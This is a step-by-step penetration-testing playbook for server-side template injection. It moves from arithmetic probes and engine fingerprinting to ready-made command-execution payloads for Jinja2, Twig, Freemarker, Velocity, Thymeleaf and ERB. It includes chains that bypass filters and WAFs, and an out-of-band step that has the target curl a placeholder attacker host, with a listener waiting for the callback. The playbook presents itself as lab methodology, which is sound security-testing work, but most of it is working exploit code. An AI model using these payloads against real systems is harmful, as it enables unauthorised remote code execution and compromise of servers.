> **Purpose:** server-side template injection happens when user input is concatenated into a template before it is rendered. The engine evaluates your text as code, so `{{7*7}}` becomes `49` and a class walker becomes a shell. The work is proving evaluation, naming the engine, then using the shortest engine-specific path to command execution.

## Detect template injection

### Step 01 — Send arithmetic probes

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>?name=%7B%7B7*7%7D%7D"
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>?name=%24%7B7*7%7D"
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>?name=%3C%25%3D%207*7%20%25%3E"
curl -sS -X POST "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/json" -d '{"name":"{{7*7}}"}'
```

**Look for:** `49` where the literal `{{7*7}}` should have been echoed, in a field name, an email template, a filename, a PDF title or an error page.
**Decision:** `49` appears → the input reaches a template engine; go to Step 02. The literal text appears → try a different sink before giving up. An error page appears → read the engine name from it and confirm in Step 02.
**Next:** Step 02.
**Common mistake:** testing only the visible query parameter. Header values, JSON fields, filenames, order notes and support-ticket bodies are often rendered later by a template.
**Evidence:** the request, the response line with `49`, and the type of page that rendered it.

### Step 02 — Name the engine

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```text
{{7*7}}      Jinja2, Twig, Nunjucks, Pebble  -> 49
{{7*'7'}}    Jinja2 -> 7777777   unpatched Twig -> 49
${7*7}       Freemarker, Velocity, JSP EL    -> 49
*{7*7}       Thymeleaf (Spring)              -> 49
<%= 7*7 %>   ERB, EJS, ASP                   -> 49
#{7*7}       Ruby string interpolation       -> 49
```

```bash
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>?name=%7B%7B7*'7'%7D%7D"
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>?name=%7B%7B7%2F0%7D%7D"
```

**Look for:** the multiplication identity (`7777777` means Jinja2), a traceback that names Twig, FreeMarker, Velocity, Thymeleaf or ERB, or an error that quotes a library.
**Decision:** Jinja2 → Step 04. Twig → Step 05. Anything Java or Ruby → Step 06. Still ambiguous → continue to Step 03 and use a payload that fails differently per engine.
**Next:** Step 03 if the engine is still unknown, otherwise Step 04, 05 or 06.
**Common mistake:** treating `{{7*7}}` alone as proof of Jinja2. Twig, Nunjucks and Pebble answer the same way.
**Evidence:** the probe, the response, and the engine version from the error or the `Server`/`X-Powered-By` headers.

### Step 03 — Confirm evaluation in non-reflected sinks

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "name=canary{{7*7}}1337"
curl -sS -H "User-Agent: canary{{7*7}}1337" "http://<TARGET_IP>:<TARGET_PORT>/<PATH>"
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>?q={{7*7}}" -o /tmp/ssti.html
grep -n "canary.*49\|49.*1337" /tmp/ssti.html
```

**Look for:** the evaluated value inside a generated document (PDF, invoice, report, email preview) or inside a value that is written to a file and read back later.
**Decision:** evaluation fires in a stored or generated artefact → that is the injection point to exploit, even if the live response looks clean. No sink evaluates → the first hit was client-side or a coincidence; re-test the input that produced it.
**Next:** Step 04, 05 or 06 for the engine named in Step 02.
**Common mistake:** assuming the sink is the page you sent the request to. Grep the response body, generated files, mail headers and logs for the evaluated value.
**Evidence:** the input, the artefact, and the evaluated `49` inside it.

## Exploit by engine

### Step 04 — Jinja2 (Flask, Django-adjacent)

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```text
{{ config }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__["os"].popen("id").read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

```bash
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>?name=%7B%7Bcycler.__init__.__globals__.os.popen('id').read()%7D%7D"
```

**Look for:** `uid=33(www-data)` or equivalent in the response, or the full object graph from `subclasses()`.
**Decision:** `os` results → command execution; you can stop at Step 07 and record it. The payload is filtered → rebuild it with `|attr()` in Step 05, or move to Step 06 if the app is not Python.
**Next:** Step 07 (prove and record) once a command runs.
**Common mistake:** assuming every `{{ }}` is Jinja2. A Django template will render the braces literally and the payload tells you nothing about Python.
**Evidence:** the payload, the command output, and the parameter that carried it.

### Step 05 — Jinja2 with a filter in the way

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```text
{{ ''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')() }}
{{ request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('id')|attr('read')() }}
```

**Look for:** the same object graph and command output, built without dots, underscores or quotes that the filter blocks.
**Decision:** the filtered variant returns output → the filter is bypassed; record the exact bypass. It is also blocked → enumerate the blocked token and try the `request.application` chain or a different global (`url_for`, `get_flashed_messages`).
**Next:** Step 07.
**Common mistake:** sending a payload the WAF blocks over and over. Change the structure (attributes, indexing, string concatenation) instead of the command.
**Evidence:** the blocked payload, the bypass, and the command output.

### Step 06 — Twig, Freemarker, Velocity, Thymeleaf or ERB

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```text
Twig 1.x   {{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}
Twig 1.x   {{['id']|map('system')|join}}
Twig 1.x   {{['id']|filter('system')}}
Freemarker <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
Velocity   #set($x=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
Thymeleaf  *{T(java.lang.Runtime).getRuntime().exec('id')}
ERB        <%= system('id') %>   <%= `id` %>
```

```bash
curl -sS --data-urlencode "name=<#assign ex=\"freemarker.template.utility.Execute\"?new()>\${ex(\"id\")}" \
  "http://<TARGET_IP>:<TARGET_PORT>/<PATH>"
```

**Look for:** command output or an engine error that shows the class/utility was loaded.
**Decision:** output → Step 07. Sandbox or class-loader error → the engine is patched for that gadget; try the engine's sandbox escape or move to a different feature (report template, PDF export, email preview).
**Next:** Step 07.
**Common mistake:** pasting a Twig payload into Freemarker. The engine named in Step 02 decides which syntax is legal.
**Evidence:** the engine, the payload, and the output.

### Step 07 — Prove execution and reach out-of-band

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
# listener for blind injection
python3 -m http.server <LOCAL_PORT>
```

```text
{{ cycler.__init__.__globals__.os.popen('curl http://<ATTACKER_IP>:<LOCAL_PORT>/ssti').read() }}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("curl http://<ATTACKER_IP>:<LOCAL_PORT>/ssti")}
```

```bash
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>?name=%7B%7Bcycler.__init__.__globals__.os.popen('id').read()%7D%7D"
```

**Look for:** the command output in the page, or a GET for `/ssti` in the listener log when the response is blank.
**Decision:** out-of-band hit → blind RCE confirmed; report it with the callback. No hit and no output → the payload may be evaluated in a sandboxed context; record the evaluated arithmetic from Step 01 as the finding and stop.
**Next:** evidence capture and cleanup.
**Common mistake:** calling blind SSTI "not exploitable" because the page did not change. A callback proves the command ran.
**Evidence:** the payload, the command output or listener log, and the timestamp.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| `{{7*7}}` renders `49` | Name the engine (Step 02) | Report it as Jinja2 immediately |
| `{{7*'7'}}` renders `7777777` | Jinja2 path (Step 04) | Continue guessing |
| `${7*7}` renders `49` | Java/Ruby engines (Step 06) | Use Jinja2 syntax |
| Evaluation only in a PDF or email | Treat the sink as the target | Test only the visible page |
| Payload blocked by a filter | Rebuild with `attr()` (Step 05) | Resend the same payload |
| Page never changes | Callback test (Step 07) | Declare it unexploitable |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Braces render literally | Not a template sink, or auto-escaped | Try another sink (headers, filenames, stored fields) |
| `49` but payload does nothing | Sandbox or restricted globals | Enumerate available globals; try the engine's documented escape |
| Traceback leaks source paths | Debug mode on | Record it; it also names the engine |
| WAF blocks `{{` | Signature filtering | Encode the braces, split the expression, or use `{%` blocks |
| Callback never arrives | Egress filtering | Try DNS, or read the command output in the response |
| Works once then errors | Template cached after first render | Reopen the feature or use a new session |

## Evidence

- The exact input and the parameter, header or file field that carried it.
- The evaluated arithmetic and the engine fingerprint.
- The command output, or the out-of-band callback with its timestamp.
- Whether the sink was reflected, stored or generated into a document.
- Cleanup of any stored payload or template change.

## References

- PortSwigger server-side template injection: <https://portswigger.net/web-security/server-side-template-injection>
- OWASP WSTG — testing for SSTI: <https://owasp.org/www-project-web-security-testing-guide/>
- `man curl`.

## Verification note

Commands and payloads were adapted from the private lotus-vault field notes and syntax-checked against the locally installed `curl` and `python3`. No target or template engine was contacted, so every step is **Documented**. Engine behaviour, sandboxing and filter rules are environment dependent; Steps 04–07 are **Conditional** and only run against an authorised lab.
